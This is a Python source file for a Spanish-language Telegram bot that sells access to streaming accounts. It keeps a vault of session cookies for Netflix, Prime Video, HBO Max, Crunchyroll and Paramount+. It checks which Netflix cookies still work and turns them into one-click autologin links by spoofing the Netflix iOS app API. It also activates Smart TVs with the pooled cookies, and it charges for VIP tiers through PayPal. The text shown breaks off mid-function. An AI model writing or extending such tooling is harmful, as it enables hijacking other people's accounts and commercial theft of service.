import asyncio
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
from modulo_paramount import registrar_modulo_paramount
import os, time, asyncio, zipfile, io, re, html, random, requests
from datetime import datetime
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.constants import ParseMode
from telegram.ext import ApplicationBuilder, CommandHandler, CallbackQueryHandler, ContextTypes, MessageHandler, filters
from telegram.request import HTTPXRequest

try:
    from modulos import netflix, prime, hbo, crunchyroll, paramount, RUTAS_COOKIES
except ImportError:
    RUTAS_COOKIES = {
        "netflix": "cookiesnetf/netflix.txt",
        "prime": "cookiesprime/prime.txt",
        "hbo": "cookieshbo/hbo.txt",
        "crunchyroll": "cookiescrunch/crunchyroll.txt",
        "paramount": "cookiesparam/paramount.txt"
    }

def _cargar_token():
    if os.path.exists(".env"):
        with open(".env", "r", encoding="utf-8") as ef:
            for line in ef:
                if line.strip().startswith("BOT_TOKEN="):
                    return line.strip().split("=", 1)[1].strip()
    return os.getenv("BOT_TOKEN", "")

TOKEN = _cargar_token()
import json
ADMINS_BASE = [7540536474]

def cargar_admins():
    if os.path.exists("admins.json"):
        try:
            with open("admins.json", "r", encoding="utf-8") as af:
                datos = json.load(af)
                return list(dict.fromkeys(ADMINS_BASE + [int(x) for x in datos]))
        except Exception:
            pass
    return list(ADMINS_BASE)

ADMINS = cargar_admins()

def guardar_admins():
    with open("admins.json", "w", encoding="utf-8") as af:
        json.dump(ADMINS, af)

def es_admin(uid):
    return uid in ADMINS

def registrar_log(msg):
    try:
        ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        linea = f"[{ts}] {msg}\n"
        lineas = []
        if os.path.exists("bot.log"):
            with open("bot.log", "r", encoding="utf-8", errors="ignore") as lf:
                lineas = lf.readlines()
        lineas.append(linea)
        if len(lineas) > 500:
            lineas = lineas[-500:]
        with open("bot.log", "w", encoding="utf-8") as lf:
            lf.writelines(lineas)
    except Exception:
        pass
WATERMARK = "Made By 👑 <b>The King Mau</b>"
bot_activo, esperando_codigo = True, {}
esperando_checker = {}
activaciones_hoy = {}
ARCHIVOS = RUTAS_COOKIES
PLATS_SOLO_TV = {"prime", "hbo", "crunchyroll", "paramount"}
NOMBRES_DISPLAY = {
    "netflix": "🔴 Netflix",
    "prime": "🎬 Prime Video",
    "hbo": "🟣 HBO Max",
    "crunchyroll": "🟠 Crunchyroll",
    "paramount": "⛰️ Paramount+"
}
INFO_TV_PLATS = {
    "netflix": {"titulo": "NETFLIX", "emoji": "🔴", "carpeta": "cookiesnetf", "cmd": "/tv", "ejemplo": "12345678"},
    "prime": {"titulo": "PRIME VIDEO", "emoji": "🎬", "carpeta": "cookiesprime", "cmd": "/pv", "ejemplo": "A1B2C3"},
    "hbo": {"titulo": "HBO MAX", "emoji": "🟣", "carpeta": "cookieshbo", "cmd": "/hb", "ejemplo": "123456"},
    "crunchyroll": {"titulo": "CRUNCHYROLL", "emoji": "🟠", "carpeta": "cookiescrunch", "cmd": "/cr", "ejemplo": "262822"},
    "paramount": {"titulo": "PARAMOUNT+", "emoji": "⛰️", "carpeta": "cookiesparam", "cmd": "/pa", "ejemplo": "654321"}
}

proxies_list = []
USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/124.0.0.0 Safari/537.36"
)

def obtener_fichas(plat):
    arc = ARCHIVOS.get(plat)
    if not arc or not os.path.exists(arc): return []
    with open(arc, "r", encoding="utf-8", errors="ignore") as f:
        return [b.strip() for b in f.read().split("===") if b.strip()]

def consumir_ficha(plat):
    arc, fichas = ARCHIVOS.get(plat), obtener_fichas(plat)
    if not fichas or not arc: return None
    asig = fichas.pop(0)
    with open(arc, "w", encoding="utf-8") as f:
        for b in fichas: f.write(b + "\n===\n")
    return asig

def devolver_ficha(plat, f_txt):
    arc, fichas = ARCHIVOS.get(plat), obtener_fichas(plat)
    if not arc or not f_txt: return
    fichas.insert(0, f_txt)
    with open(arc, "w", encoding="utf-8") as f:
        for b in fichas: f.write(b + "\n===\n")

def guardar_en_cofre(plat, bloques):
    arc = ARCHIVOS.get(plat)
    if not arc or not bloques: return 0
    carpeta = os.path.dirname(arc)
    if carpeta: os.makedirs(carpeta, exist_ok=True)
    limpios = [b.strip() for b in bloques if b and b.strip()]
    if not limpios: return 0
    prev = open(arc, "r", encoding="utf-8", errors="ignore").read().strip() if os.path.exists(arc) else ""
    with open(arc, "w", encoding="utf-8") as f:
        for b in limpios: f.write(b + "\n===\n")
        if prev: f.write(prev + "\n===\n")
    return len(limpios)

def varrer_cofre_plat(plat):
    arc = ARCHIVOS.get(plat)
    if not arc or not os.path.exists(arc): return 0, 0
    with open(arc, "r", encoding="utf-8", errors="ignore") as f: raw = f.read()
    bloques_iniciales = [b.strip() for b in raw.split("===") if b.strip()]
    antes, vistos, limpios = len(bloques_iniciales), set(), []
    for b in bloques_iniciales:
        lineas = [l.strip() for l in b.splitlines() if l.strip() and not l.strip().startswith("#")]
        bloque_limpio = "\n".join(lineas).strip()
        if len(bloque_limpio) >= 4 and bloque_limpio not in vistos:
            vistos.add(bloque_limpio)
            limpios.append(bloque_limpio)
    carpeta = os.path.dirname(arc)
    if carpeta: os.makedirs(carpeta, exist_ok=True)
    with open(arc, "w", encoding="utf-8") as f:
        for b in limpios: f.write(b + "\n===\n")
    return antes, len(limpios)

def parsear_bloques_txt(contenido):
    texto = contenido.strip()
    if not texto: return []
    if "===" in texto:
        candidatos = [b.strip() for b in texto.split("===") if b.strip()]
        validos = [b for b in candidatos if ("	" in b or b.startswith("[") or ("=" in b and not b.startswith(("Source:", "Email:", "Password:", "Name:", "Country:", "Last 4 Digits:"))))]
        return validos if validos else candidatos
    return [line.strip() for line in texto.splitlines() if line.strip()]

def es_codigo_falso(c, p):
    c = c.replace(" ", "").replace("-", "").upper()
    if len(c) < 4 or len(c) > 12 or not c.isalnum(): return True
    if c == c[0] * len(c): return True
    if c in {"1234", "12345", "123456", "1234567", "12345678", "000000", "00000000", "QWERTY", "ABCDEF"}: return True
    if p == "netflix" and (not c.isdigit() or len(c) not in (6, 8)): return True
    return False

def extraer_telemetria(ficha_texto):
    datos = {"plan": "Premium Ultra HD", "pais": "GLOBAL", "calidad": "4K HDR", "pantallas": "4", "integridad": "Activa / Operativa"}
    pm = re.search(r"(?:Plano|Plan|Subscription):\s*([^\n\r]+)", ficha_texto, re.IGNORECASE)
    if pm: datos["plan"] = pm.group(1).strip()
    pam = re.search(r"(?:País|Pais|Country):\s*([^\n\r]+)", ficha_texto, re.IGNORECASE)
    if pam: datos["pais"] = pam.group(1).strip()
    qm = re.search(r"(?:Calidad|Quality|Resolution):\s*([^\n\r]+)", ficha_texto, re.IGNORECASE)
    if qm: datos["calidad"] = qm.group(1).strip()
    sm = re.search(r"(?:Pantallas|Screens|Profiles):\s*([^\n\r]+)", ficha_texto, re.IGNORECASE)
    if sm: datos["pantallas"] = sm.group(1).strip()
    return datos

def _extraer_cookies_ficha(ficha_texto):
    cookies = {}
    for m in re.finditer(r"\b(NetflixId|SecureNetflixId|nfvdid|OptanonConsent)\b\s*[:=]\s*([^\s;\"']+)", ficha_texto, re.IGNORECASE):
        nombre = {"netflixid": "NetflixId", "securenetflixid": "SecureNetflixId", "nfvdid": "nfvdid", "optanonconsent": "OptanonConsent"}.get(m.group(1).lower(), m.group(1))
        cookies[nombre] = m.group(2).strip()
    for linea in ficha_texto.splitlines():
        partes = linea.split("\t") if "\t" in linea else re.split(r"\s+", linea.strip())
        if len(partes) >= 7:
            nombre = {"netflixid": "NetflixId", "securenetflixid": "SecureNetflixId", "nfvdid": "nfvdid", "optanonconsent": "OptanonConsent"}.get(partes[5].strip().lower())
            if nombre and nombre not in cookies:
                cookies[nombre] = partes[6].strip()
    return cookies if "NetflixId" in cookies else None

def get_vault_cookies():
    return obtener_fichas("netflix")

def pick_cookie_candidate(excluded_files=None):
    excluded = excluded_files or set()
    fichas = obtener_fichas("netflix")
    candidatos = [(idx, f) for idx, f in enumerate(fichas) if f not in excluded]
    if not candidatos:
        return None, None, None
    idx, ficha = random.choice(candidatos)
    cookies = _extraer_cookies_ficha(ficha)
    return f"ficha_{idx + 1}", ficha, cookies

def validate_cookie(cookies, proxy=None):
    session = requests.Session()
    session.cookies.update(cookies)
    try:
        r = session.get(
            "https://www.netflix.com/account/membership",
            headers={"User-Agent": USER_AGENT},
            proxies=proxy,
            timeout=4,
            verify=False,
        )
        if r.status_code != 200 or "/login" in r.url:
            return False, None, None
        country_match = re.search(r'"currentCountry"\s*:\s*"([^"]+)"', r.text) or re.search(r'"countryOfSignup":\s*"([^"]+)"', r.text)
        plan_match = re.search(r'"localizedPlanName"\s*:\s*"([^"]+)"', r.text)
        return True, (country_match.group(1) if country_match else "Universal 🌍"), (plan_match.group(1) if plan_match else "Premium")
    except Exception:
        return False, None, None

def consume_cookie_file(ficha_texto):
    arc = ARCHIVOS.get("netflix")
    if not arc or not ficha_texto:
        return
    fichas = obtener_fichas("netflix")
    if ficha_texto in fichas:
        fichas.remove(ficha_texto)
        with open(arc, "w", encoding="utf-8") as f:
            for b in fichas:
                f.write(b + "\n===\n")

TOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
TOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}

TOKEN_BASE_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}


def generate_token_from_cookie(cookies, proxy=None):
    netflix_id = cookies.get("NetflixId")
    if not netflix_id:
        return None, "No NetflixId found in cookie"

    headers = dict(TOKEN_BASE_HEADERS)
    headers["Cookie"] = f"NetflixId={netflix_id}"

    try:
        response = requests.get(
            TOKEN_API_URL,
            params=TOKEN_QUERY_PARAMS,
            headers=headers,
            proxies=proxy,
            timeout=5,
            verify=False,
        )
        response.raise_for_status()
        data = response.json()

        token_data = (
            (((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default")
            or {}
        )
        token = token_data.get("token")
        expires = token_data.get("expires")

        if not token:
            return None, "Dead cookie (no token generated)"

        if isinstance(expires, int) and len(str(expires)) == 13:
            expires //= 1000
        date = datetime.fromtimestamp(expires).strftime("%Y-%m-%d") if expires else "N/A"

        valid, country, plan = validate_cookie(cookies, proxy=proxy)

        return {
            "token": token,
            "expires": date,
            "country": country if country else "Unknown",
            "plan": plan if plan else "Unknown",
        }, None

    except Exception as e:
        return None, str(e)


def count_vault_cookies():
    return len(get_vault_cookies())


def _procesar_nftoken_sincrono():
    vault_count = count_vault_cookies()
    if vault_count == 0:
        return None, "😔 No hay cookies en el baúl (carpeta cookiesnetf vacía)."

    error_msg = "Sin cookies válidas"
    tried = set()

    for intento in range(min(25, vault_count)):
        filename, filepath, cookies = pick_cookie_candidate(excluded_files=tried)
        if not filename:
            break
        tried.add(filepath)

        if not cookies:
            consume_cookie_file(filepath)
            continue

        proxy = random.choice(proxies_list) if proxies_list else None
        print(f"[*] Probando cookie: {filename} (Intento {intento+1})")

        valid, _, _ = validate_cookie(cookies, proxy=proxy)
        if not valid:
            print(f"[!] Cookie muerta descartada: {filename}")
            consume_cookie_file(filepath)
            continue

        token_data, error = generate_token_from_cookie(cookies, proxy=proxy)
        if token_data:
            consume_cookie_file(filepath)
            print(f"[+] ¡Token generado con éxito usando {filename}!")
            return token_data, None

        if error and "Dead cookie" in error:
            consume_cookie_file(filepath)

        if error and "Dead cookie" in error:
            consume_cookie_file(filepath)

        if error and "Dead cookie" in error:
            consume_cookie_file(filepath)

        error_msg = error
        print(f"[!] Error generando token con {filename}: {error}")

    return None, error_msg


async def gen_nftoken_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    chat_id = query.message.chat.id
    message_id = query.message.message_id

    await context.bot.edit_message_text(
        chat_id=chat_id,
        message_id=message_id,
        text="🔐 <b>Generando acceso NFToken...</b> ⚙️",
        parse_mode=ParseMode.HTML,
    )

    result, error_msg = await asyncio.to_thread(_procesar_nftoken_sincrono)

    if result:
        if query.from_user: registrar_uso_gratis(query.from_user.id)
        token = result["token"]
        nombre_user = html.escape(query.from_user.first_name if query.from_user and query.from_user.first_name else "Usuario")
        pais = html.escape(str(result.get("country", "Universal 🌍")))
        plan = html.escape(str(result.get("plan", "Premium")))
        vence = html.escape(str(result.get("expires", "N/A")))

        pc_url = f"https://netflix.com/?nftoken={token}"
        mobile_url = f"https://netflix.com/unsupported?nftoken={token}"
        tv_url = f"https://netflix.com/tv2?nftoken={token}"

        texto = (
            f"🎉🍿 <b>¡FELICIDADES {nombre_user}! NFTOKEN GENERADO</b> 🍿🎉\n"
            "====================================\n"
            "👤 <b>Generado por:</b> 👑 <b>The King Mau</b>\n"
            f"🌍 <b>Región:</b> <code>{pais}</code>\n"
            f"💎 <b>Tipo de cuenta / Plan:</b> <code>{plan}</code>\n"
            f"📅 <b>Vencimiento:</b> <code>{vence}</code>\n\n"
            "╔══════════════════════════════════╗\n"
            "💻 <b>PC LOGIN</b>\n"
            "====================================\n"
            f"<code>{html.escape(pc_url)}</code>\n"
            "╚══════════════════════════════════╝\n\n"
            "╔══════════════════════════════════╗\n"
            "📱 <b>MOBILE LOGIN</b>\n"
            "====================================\n"
            f"<code>{html.escape(mobile_url)}</code>\n"
            "╚══════════════════════════════════╝\n\n"
            "╔══════════════════════════════════╗\n"
            "📺 <b>TV LOGIN</b>\n"
            "====================================\n"
            f"<code>{html.escape(tv_url)}</code>\n"
            "╚══════════════════════════════════╝\n\n"
            f"<i>{WATERMARK}</i>"
        )

        keyboard = InlineKeyboardMarkup(
            [
                [
                    InlineKeyboardButton("💻 Abrir en PC", url=pc_url),
                    InlineKeyboardButton("📱 Móvil", url=mobile_url),
                ],
                [InlineKeyboardButton("📺 Activar en TV", url=tv_url)],
                [
                    InlineKeyboardButton("🔄 Generar otro", callback_data="accion_nftoken"),
                    InlineKeyboardButton("🔙 Menú Principal", callback_data="menu"),
                ],
            ]
        )

        await context.bot.edit_message_text(
            chat_id=chat_id,
            message_id=message_id,
            text=texto,
            parse_mode=ParseMode.HTML,
            reply_markup=keyboard,
            disable_web_page_preview=True,
        )
    else:
        texto = (
            "⚠️ <b>No se pudo generar el NFToken</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📌 <b>Motivo:</b> <code>{html.escape(str(error_msg))}</code>"
        )
        keyboard = InlineKeyboardMarkup(
            [
                [InlineKeyboardButton("🔄 Reintentar", callback_data="accion_nftoken")],
                [InlineKeyboardButton("🔙 Volver a Netflix", callback_data="panel_netflix")],
            ]
        )
        await context.bot.edit_message_text(
            chat_id=chat_id,
            message_id=message_id,
            text=texto,
            parse_mode=ParseMode.HTML,
            reply_markup=keyboard,
        )

def texto_activacion_tv(plat):
    info = INFO_TV_PLATS.get(plat, {"titulo": plat.upper(), "emoji": "📺", "carpeta": f"cookies{plat}", "cmd": "/tv", "ejemplo": "123456"})
    return (
        f"⚡ <b>THE KING MAU • ACTIVAR {info['titulo']} (COOKIES)</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"┌─ {info['emoji']} <b>Activación {info['titulo'].title()} TV (Cookies)</b>\n"
        f"│ 🍪 Activación utilizando cookies del bot (<code>{info['carpeta']}</code>).\n"
        "│ 📺 Envía el código que aparece en tu Smart TV.\n"
        f"│ 💡 <i>Ejemplo: <code>{info['ejemplo']}</code> o usa <code>{info['cmd']} {info['ejemplo']}</code></i>\n"
        "└───────────────────────\n\n"
        "<i>Esperando el envío del código en el chat...</i>"
    )

def teclado_activacion_tv(plat):
    volver_cb = "smarttv_menu" if plat != "netflix" else "panel_netflix"
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🚫 Cancelar Operación", callback_data="cancelar_codigo")],
        [InlineKeyboardButton("⬅️ Volver", callback_data=volver_cb)]
    ])

async def tarea_limpieza(app):
    try:
        while True:
            await asyncio.sleep(30)
            ahora, exp = time.time(), []
            for uid, d in esperando_codigo.items():
                if ahora - d["tiempo"] > 300:
                    if d.get("ficha"): devolver_ficha(d["plataforma"], d["ficha"])
                    exp.append(uid)
            for uid in exp:
                esperando_codigo.pop(uid, None)
                try: await app.bot.send_message(chat_id=uid, text="⏱️ <b>Tempo expirado</b>", parse_mode="HTML")
                except Exception: pass
    except asyncio.CancelledError: pass

async def post_init(application):
    try:
        await application.bot.set_my_commands([
            ("start", "Abrir el menú principal"),
            ("menu", "Panel de acceso rápido"),
            ("tv", "Reclamar cuenta para TV"),
            ("phone", "Reclamar cuenta para Celular"),
            ("pc", "Reclamar cuenta para PC"),
            ("stats", "Ver estadísticas del cofre"),
            ("ayuda", "Ver guía de comandos"),
        ])
    except Exception:
        pass
    imprimir_panel_termux()
    application.bot_data["tarea_limpieza"] = asyncio.create_task(tarea_limpieza(application))

async def post_shutdown(application):
    t = application.bot_data.get("tarea_limpieza")
    if t and not t.done():
        t.cancel()
        try:
            await t
        except asyncio.CancelledError:
            pass

def imprimir_panel_termux():
    os.system("clear")
    R, C, M, AM, V, AZ, B, RST = "\033[91m", "\033[96m", "\033[95m", "\033[93m", "\033[92m", "\033[94m", "\033[1m", "\033[0m"
    borde_top = f"{R}╔══════════════════════════════════════════════════╗{RST}"
    borde_mid = f"{R}╠═════════════╦═══════════════╦═══════╦════════════╣{RST}"
    borde_bot = f"{R}╚═════════════╩═══════════════╩═══════╩════════════╝{RST}"
    titulo    = f"{R}║{RST}{B}       ⚡ BOT-PANEL : The_king_Mau_bot ⚡        {RST}{R}║{RST}"
    cabecera  = f"{R}║{RST} {B}PLATAFORMA{RST}  {R}║{RST} {B}ORIGEN{RST}        {R}║{RST} {B}STOCK{RST} {R}║{RST} {B}ESTADO{RST}     {R}║{RST}"
    print(f"{borde_top}\n{titulo}\n{borde_mid}\n{cabecera}\n{borde_mid}")
    plats = [
        ("Netflix", "cookiesnetf", "netflix", R),
        ("Prime Video", "cookiesprime", "prime", C),
        ("HBO Max", "cookieshbo", "hbo", M),
        ("Crunchyroll", "cookiescrunch", "crunchyroll", AM),
        ("Paramount+", "cookiesparam", "paramount", AZ),
    ]
    for n, c, k, col in plats:
        t = len(obtener_fichas(k)) if k in ARCHIVOS else 0
        est = f"{V}🟢 Activo{RST} " if t > 0 else f"{R}🔴 Vacío{RST}  "
        print(f"{R}║{RST} {col}{n.ljust(11)}{RST} {R}║{RST} {c.ljust(13)} {R}║{RST} {str(t).center(5)} {R}║{RST} {est} {R}║{RST}")
    print(f"{borde_bot}\n{V}[*]{RST} Bot activo — Presiona {B}Ctrl+C{RST} para detener.\n")


def generar_texto_menu(nombre, uid=None):
    estado_motor = "[ONLINE 🟢]" if bot_activo else "[PAUSADO 🔴]"
    hoy = activaciones_hoy.get(uid, 0) if uid is not None else 0
    return (
        "⚡ <b>THE KING MAU • CORE SYSTEM</b>\n"
        "┌─ ✦ <b>ESTADO DE LA SESIÓN</b>\n"
        f"│ • Operador: <b>{nombre}</b>\n"
        f"│ • Activaciones Hoy: <b>{hoy}</b>\n"
        "│ • Motor de Activación: Core v4.5\n"
        f"│ {estado_motor}\n"
        "└───────────────────────\n\n"
        "<i>Selecciona un módulo operativo a continuación:</i>"
    )

def texto_disponibilidad():
    ahora = datetime.now().strftime("%d/%m %H:%M:%S")
    lineas = [f"{NOMBRES_DISPLAY[k]}: <b>{len(obtener_fichas(k))}</b>" for k in NOMBRES_DISPLAY]
    return (
        "✦ <b>Disponibilidad</b>\n\n"
        "Bot disponible\n\n"
        + "\n\n".join(lineas)
        + f"\n\nConsulta a las {ahora}\n\n"
        "<i>Este panel muestra registros locales; no verifica sesiones ni disponibilidad de las plataformas.</i>"
    )

def kb_disponibilidad():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("↻ Actualizar", callback_data="disponibilidad_menu")],
        [InlineKeyboardButton("⌂ Inicio", callback_data="menu")]
    ])

def cargar_pago():
    return _jload("pago.json", {}).get("texto", "💳 <b>Métodos de pago:</b> Configurar con <code>/setpago</code>")

def texto_planes(uid):
    return (
        "✦ <b>THE KING MAU VIP</b>\n\n"
        "✨ <b>VENTAJAS EXCLUSIVAS PARA MIEMBROS VIP</b>\n"
        "• 🚀 Activaciones ilimitadas, sin límite diario\n"
        "• 🌐 Válido para todas las plataformas\n\n"
        f"🆓 <i>Sin VIP: {LIMITE_GRATIS_DIA} activaciones por día, sumando todas las plataformas.</i>\n\n"
        f"🆔 <b>Tu ID:</b> <code>{uid}</code>\n"
        "Elige un plan o canjea una clave VIP:"
    )

def kb_planes():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("👑 VIP Mensual — $4 USD (30 días)", url="https://paypal.me/MauricioA13/4")],
        [InlineKeyboardButton("👑 VIP Trimestral — $10 USD (90 días)", url="https://paypal.me/MauricioA13/10")],
        [InlineKeyboardButton("👑 VIP Anual — $25 USD (365 días)", url="https://paypal.me/MauricioA13/25")],
        [InlineKeyboardButton("📲 Enviar Comprobante al Admin", url="tg://user?id=7540536474")],
        [InlineKeyboardButton("🔑 Canjear Clave / Key", callback_data="canjear_key")],
        [InlineKeyboardButton("◀️ Volver al Menú", callback_data="menu")]
    ])

def texto_limite():
    return f"✦ <b>LÍMITE DIARIO ALCANZADO</b>\n\nYa usaste tus <b>{LIMITE_GRATIS_DIA} activaciones gratuitas</b> de hoy.\nEl límite se reinicia a la <b>medianoche</b>.\n\n👑 <i>Con cualquier plan VIP no hay límite de uso.</i>"
def generar_teclado(uid=None):
    filas = [[InlineKeyboardButton("⚡ ACTIVAR SMART TV ›", callback_data="smarttv_menu")]]
    if uid is not None and es_admin(uid):
        filas.append([InlineKeyboardButton("🔍 BOT CHECKER ›", callback_data="checker_main"), InlineKeyboardButton("🍪 COFRE PRIVADO ›", callback_data="cofre_main")])
    elif uid is not None and not es_vip(uid):
        filas.append([InlineKeyboardButton("👑 Adquirir VIP", callback_data="planes_vip"), InlineKeyboardButton("🔑 Canjear Key", callback_data="canjear_key")])
    filas.append([InlineKeyboardButton("🔄 Actualizar", callback_data="actualizar_menu")])
    return InlineKeyboardMarkup(filas)

def kb_checker():
    return InlineKeyboardMarkup([[InlineKeyboardButton("📄 Verificar TXT / Cookies", callback_data="checker_verif"), InlineKeyboardButton("🔙 Menú Principal", callback_data="menu")]])

def kb_checker_plats():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔴 Netflix", callback_data="chkplat_netflix"), InlineKeyboardButton("🎬 Prime Video", callback_data="chkplat_prime")],
        [InlineKeyboardButton("🟣 HBO Max", callback_data="chkplat_hbo"), InlineKeyboardButton("🟠 Crunchyroll", callback_data="chkplat_crunchyroll")],
        [InlineKeyboardButton("⛰️ Paramount+", callback_data="chkplat_paramount"), InlineKeyboardButton("🔙 Volver", callback_data="checker_main")]
    ])

def kb_netflix_central():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📺 ACTIVAR SMART TV (CÓDIGO)", callback_data="btn_netflix")],
        [
            InlineKeyboardButton("📱 SESIÓN MÓVIL", callback_data="nf_modo_movil"),
            InlineKeyboardButton("💻 SESIÓN PC", callback_data="nf_modo_pc")
        ],
        [
            InlineKeyboardButton("🖥️ SESIÓN TV URL", callback_data="nf_modo_tv"),
            InlineKeyboardButton("🔑 SOLO TOKEN PRO", callback_data="nf_modo_token")
        ],
        [InlineKeyboardButton("📊 TELEMETRÍA DE CUENTA", callback_data="telemetria_netflix")],
        [InlineKeyboardButton("⬅️ Volver a Smart TV", callback_data="smarttv_menu")],
        [InlineKeyboardButton("🏠 Terminal Principal", callback_data="menu")]
    ])

def texto_netflix_central():
    return (
        "⚡ <b>THE KING MAU • NETFLIX CENTRAL</b> ⚡\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "┌─ 🔴 <b>PAINEL OPERACIONAL NETFLIX</b>\n"
        "│ • Smart TV: ativação direta via código numérico\n"
        "│ • Token Pro: injeção para extensão de navegador\n"
        "│ • Autologin: link de sessão única para Celular / PC\n"
        "│ • Telemetria: consulta de plano, telas e integridade\n"
        "└───────────────────────\n\n"
        "<i>Selecione o protocolo desejado abaixo:</i>"
    )

async def start(update, context):
    u = update.effective_user
    if not u: return
    nom = u.first_name if u else "Usuario"
    uid = u.id if u else None
    if uid is not None:
        esperando_checker.pop(uid, None)
    txt = generar_texto_menu(nom, uid)
    if update.callback_query:
        try:
            await update.callback_query.answer()
            await update.callback_query.edit_message_text(text=txt, reply_markup=generar_teclado(u.id), parse_mode="HTML")
        except Exception: pass
    else: await update.message.reply_text(text=txt, reply_markup=generar_teclado(u.id), parse_mode="HTML")

async def iniciar_flujo_tv(update, plat):
    q = update.callback_query
    u = update.effective_user
    if not bot_activo or len(obtener_fichas(plat)) == 0:
        return await q.answer("⚠️ ¡STOCK AGOTADO!", show_alert=True)
    try: await q.answer()
    except Exception: pass
    esperando_codigo[u.id] = {"plataforma": plat, "tiempo": time.time()}
    return await q.edit_message_text(texto_activacion_tv(plat), reply_markup=teclado_activacion_tv(plat), parse_mode="HTML")

async def manejar_botones(update, context):
    global bot_activo
    q, u = update.callback_query, update.effective_user
    if not u:
        return
    data, nom = q.data, u.first_name if u else "Usuario"
    async def safe_answer():
        try: await q.answer()
        except Exception: pass

    if data in ["actualizar_menu", "cancelar_codigo", "start", "menu", "smarttv_menu"] or data.startswith("panel_"):
        esperando_checker.pop(u.id, None)
        if u.id in esperando_codigo:
            esperando_codigo.pop(u.id)
            imprimir_panel_termux()
        if data in ["actualizar_menu", "cancelar_codigo", "start", "menu"]:
            await safe_answer()
            return await q.edit_message_text(text=generar_texto_menu(nom, u.id), reply_markup=generar_teclado(u.id), parse_mode="HTML")
        if data == "disponibilidad_menu":
            await safe_answer()
            try:
                return await q.edit_message_text(text=texto_disponibilidad(), reply_markup=kb_disponibilidad(), parse_mode="HTML")
            except Exception:
                return
        if data == "planes_vip":
            await safe_answer()
            return await q.edit_message_text(texto_planes(u.id), reply_markup=kb_planes(), parse_mode="HTML")
        if data == "canjear_key":
            esperando_codigo.pop(u.id, None); esperando_key.add(u.id); await safe_answer()
            return await q.edit_message_text("🔑 <b>CANJEAR CLAVE VIP</b>\nEnvía tu clave (ej: <code>KING-XXXX-XXXX</code>):", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Volver", callback_data="menu")]]), parse_mode="HTML")
        if (data.startswith("btn_") or data in ("nf_modo_movil","nf_modo_pc","nf_modo_tv","nf_modo_token","accion_nftoken") or (data.startswith("panel_") and data.replace("panel_","") in PLATS_SOLO_TV)) and not puede_activar(u.id):
            await safe_answer()
